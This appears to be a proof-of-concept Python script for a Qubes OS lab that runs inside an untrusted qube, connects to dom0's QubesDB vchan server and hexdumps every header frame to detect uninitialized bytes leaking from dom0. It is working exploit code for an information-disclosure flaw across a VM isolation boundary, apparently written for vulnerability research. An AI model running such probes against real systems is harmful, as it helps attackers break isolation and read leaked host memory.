#!/usr/bin/env python3
# vmtap.py - runs INSIDE the test qube (untrusted) on the live Qubes 4.3.2 lab.
# Simulates exactly what root in a compromised qube can do: read the RAW
# QubesDB vchan frames arriving from dom0, bypassing the qubesdb-daemon.
# It connects to dom0's per-VM qubesdb-daemon vchan server (port 111),
# performs the normal initial MULTIREAD sync, then hexdumps every 72-byte
# header dom0 sends, including the never-initialized tail bytes.
import ctypes, struct, sys, time

LIB = None
for name in ("libvchan-xen.so.1", "libvchan-xen.so", "libvchan.so.1", "libvchan.so"):
    try:
        LIB = ctypes.CDLL(name); LIBNAME = name; break
    except OSError:
        continue
if LIB is None:
    print("FATAL: no libvchan found", flush=True); sys.exit(1)

LIB.libvchan_client_init.restype = ctypes.c_void_p
LIB.libvchan_client_init.argtypes = [ctypes.c_int, ctypes.c_int]
for f in ("libvchan_recv", "libvchan_send", "libvchan_write", "libvchan_read"):
    getattr(LIB, f).restype = ctypes.c_int
    getattr(LIB, f).argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_int]
LIB.libvchan_data_ready.restype = ctypes.c_int
LIB.libvchan_data_ready.argtypes = [ctypes.c_void_p]

ctrl = LIB.libvchan_client_init(0, 111)   # server domid 0, QubesDB port 111
if not ctrl:
    print("FATAL: libvchan_client_init failed", flush=True); sys.exit(1)
print(f"[VMTAP] connected to dom0 qubesdb vchan via {LIBNAME}", flush=True)

# request initial sync exactly like the real VM daemon does: zeroed hdr
# struct qdb_hdr = type(0) + path[64](1..64) + 3 pad bytes(65..67) + u32(68..71)
hdr = bytearray(72)
hdr[0] = 2                                 # QDB_CMD_MULTIREAD, empty path
hdr = bytes(hdr)
assert len(hdr) == 72
# note: struct.pack makes a FULLY ZEROED header - the tap itself leaks nothing
if LIB.libvchan_send(ctrl, hdr, 72) < 0:
    print("FATAL: send MULTIREAD failed", flush=True); sys.exit(1)

buf = ctypes.create_string_buffer(65536)
deadline = time.time() + 75
synced = False
while time.time() < deadline:
    if LIB.libvchan_data_ready(ctrl) >= 72:
        if LIB.libvchan_recv(ctrl, buf, 72) < 0:
            print("[VMTAP] vchan closed by dom0", flush=True); break
        h = buf.raw[:72]
        typ, path, dlen = h[0], h[1:65].split(b"\0")[0], struct.unpack("<I", h[68:72])[0]
        if dlen:
            while LIB.libvchan_data_ready(ctrl) < dlen:
                time.sleep(0.01)
            LIB.libvchan_recv(ctrl, buf, dlen)  # discard data
        tail = h[65:68]
        postnul = h[1 + len(path) + 1:64]
        nz = sum(1 for x in postnul if x) + sum(1 for x in tail if x)
        tag = ""
        if path == b"" and dlen == 0 and not synced:
            synced = True
            tag = "  <-- initial sync done; dom0 remote_connected=1 now"
        print(f"[VMTAP] hdr type={typ} path={path!r} dlen={dlen} "
              f"postNUL+pad_nonzero={nz}/{(62-len(path))+3} "
              f"rawtail={h.hex()}" + tag, flush=True)
        if synced and typ in (1, 4):   # a replicated WRITE or RM after sync
            print("[VMTAP] GOT_REPLICATION_FRAME", flush=True)
            break
    else:
        time.sleep(0.02)
print("[VMTAP] exit", flush=True)
